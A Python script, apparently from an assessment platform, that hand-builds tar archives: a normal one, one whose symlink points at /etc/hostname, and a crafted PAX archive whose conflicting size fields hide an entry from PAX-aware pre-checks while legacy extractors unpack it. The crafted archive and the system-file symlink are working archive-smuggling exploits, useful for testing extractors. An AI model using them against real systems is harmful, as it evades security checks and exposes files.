#!/usr/bin/env python3
"""考核台制品包构造器：正常 / 含链接 / PAX 双视图三类 tar（字节级手工布局）。"""
import sys, tarfile, io

B = 512

def header(name, size, typeflag=b"0", linkname=b"", mtime=1765000000):
    h = bytearray(B)
    def put(off, data, ln):
        data = data[:ln]
        h[off:off + len(data)] = data
    put(0, name.encode(), 100)
    put(100, b"0000644\0", 8)
    put(108, b"0000000\0", 8)
    put(116, b"0000000\0", 8)
    put(124, ("%011o\0" % size).encode(), 12)
    put(136, ("%011o\0" % mtime).encode(), 12)
    h[148:156] = b"        "
    put(156, typeflag, 1)
    put(157, linkname.encode() if isinstance(linkname, str) else linkname, 100)
    put(257, b"ustar\0", 6)
    put(263, b"00", 2)
    put(265, b"arena\0", 32)
    put(297, b"arena\0", 32)
    h[148:156] = ("%06o\0 " % sum(h)).encode()
    return bytes(h)

def pax_records(recs):
    out = b""
    for k, v in recs.items():
        body = (" %s=%s\n" % (k, v)).encode()
        n = len(body) + len(str(len(body) + 1))
        while True:
            line = (str(n).encode() + body)
            if len(line) == n: break
            n = len(line)
        out += line
    return out

def pad(data):
    return data + b"\0" * ((B - len(data) % B) % B)

def normal(out):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, text in [("docs/readme.txt", b"Arena repo bundle.\n")]:
            ti = tarfile.TarInfo(name)
            ti.size = len(text)
            tf.addfile(ti, io.BytesIO(text))
    open(out, "wb").write(buf.getvalue())

def direct_link(out):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        ti = tarfile.TarInfo("docs/readme.txt")
        data = b"placeholder\n"
        ti.size = len(data)
        tf.addfile(ti, io.BytesIO(data))
        ln = tarfile.TarInfo("docs/usage.txt")
        ln.type = tarfile.SYMTYPE
        ln.linkname = "/etc/hostname"
        tf.addfile(ln)
    open(out, "wb").write(buf.getvalue())

def crafted(out, hidden_name, hidden_content):
    # PAX 声明 size=2048、基头 size=0：遵循 PAX 的预检只见 notes.txt；
    # 按基头推进的历史索引组件把数据区首块解析为隐藏条目并提取
    payload = hidden_content.encode()
    hidden = header(hidden_name, len(payload), b"0") + pad(payload)
    region = hidden + b"\0" * (2048 - len(hidden))
    recs = pax_records({"size": "2048"})
    blob = b"".join([
        header("PaxHeaders/notes.txt", len(recs), b"x"),
        pad(recs),
        header("notes.txt", 0, b"0"),
        region,
        b"\0" * (2 * B),
    ])
    open(out, "wb").write(blob)

kind, out = sys.argv[1], sys.argv[2]
if kind == "crafted":
    crafted(out, sys.argv[3], sys.argv[4])
else:
    {"normal": normal, "link": direct_link}[kind](out)
